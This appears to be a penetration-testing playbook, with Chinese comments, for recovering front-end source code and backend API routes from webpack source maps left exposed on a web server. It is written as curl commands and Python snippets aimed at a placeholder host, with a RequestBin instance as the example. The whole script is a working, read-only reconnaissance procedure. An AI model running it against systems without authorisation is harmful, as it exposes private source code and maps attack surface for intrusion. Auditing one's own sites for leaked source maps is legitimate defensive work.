# webpack source map 匿名泄露 → 前端源码 / 后端 API 契约还原
# 零凭据、只读 GET。示例目标是某 RequestBin 实例（web 根 /static/js/）。
# 有系统代理/TUN 时必须 --noproxy '*'，否则代理页会造出假 200/假 403。

T="http://<HOST>:<PORT>"          # 例：http://<IP>:8000
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# ---------- 0) 取构建产物，确认 webpack 与资源命名规则 ----------
curl -sS --noproxy '*' -A "$UA" -D app.hdr "$T/static/js/app.min.js" -o app.min.js
head -20 app.hdr                     # 期望 200 + Content-Length 可观（十万字节级）
grep -oE 'publicPath[:=]"?[^",;]*' app.min.js | head
grep -oE '"\./[^"]+\.js"' app.min.js | tr -d '"' | sort -u | head -50   # chunk 表

# ---------- 1) 主判据：.map 未清理且带 sourcesContent ----------
curl -sS --noproxy '*' -A "$UA" -D map.hdr "$T/static/js/app.min.js.map" -o app.min.js.map
head -20 map.hdr
python3 - <<'PY'
import json
d = json.load(open('app.min.js.map'))
sc = d.get('sourcesContent') or []
print('sources=%d  withContent=%d' % (len(d.get('sources', [])), sum(1 for c in sc if c)))
for s in d.get('sources', [])[:20]:
    print(' ', s)
PY
# 成立：HTTP 200 + JSON + sources 里是 webpack:///./src/app.js、./src/page/*.vue、./src/components/*.vue 这类原始路径

# ---------- 2) 把原始源码还原落盘 ----------
python3 - <<'PY'
import json, os
d = json.load(open('app.min.js.map'))
for s, c in zip(d['sources'], d.get('sourcesContent') or []):
    if not c:
        continue
    p = s.replace('webpack:///', '').replace('webpack://', '')
    p = p.lstrip('/').replace('..', '_')
    os.makedirs(os.path.dirname(p) or '.', exist_ok=True)
    open(p, 'w').write(c)
    print('wrote', p, len(c))
PY

# ---------- 3) 逐个 chunk 的 .map 一般同样可下 ----------
for c in $(grep -oE '"\./[^"]+\.js"' app.min.js | tr -d '"' | sort -u); do
  f=${c#./}
  printf '%-55s ' "$f.map"
  curl -sS --noproxy '*' -A "$UA" -o /dev/null -w '%{http_code} %{size_download}\n' "$T/static/js/$f.map"
done

# ---------- 4) 从还原源码抽真实后端契约 ----------
# axios 实例调用（本例：u.a.get("/api/v1/bins/".concat(this.id,"/requests"))）
grep -rhoE '\.(get|post|put|delete|patch)\(["'"'"'`][^"'"'"'`]{3,}' . | sort -u | head -100
# 兜底：直接扫路径字面量
grep -rhoE '/api/v[0-9]+/[A-Za-z0-9_/{}.$-]+' . | sort -u | head -100

# ---------- 5) 阴性对照（避免把「有 200」当「有源码」） ----------
# 未构建的 /static/js/app.js 通常是 404 或极小回包，说明泄露的正是 build 产物未清理的 sourcemap
curl -sS --noproxy '*' -o /dev/null -w 'app.js: %{http_code} %{size_download}\n' "$T/static/js/app.js"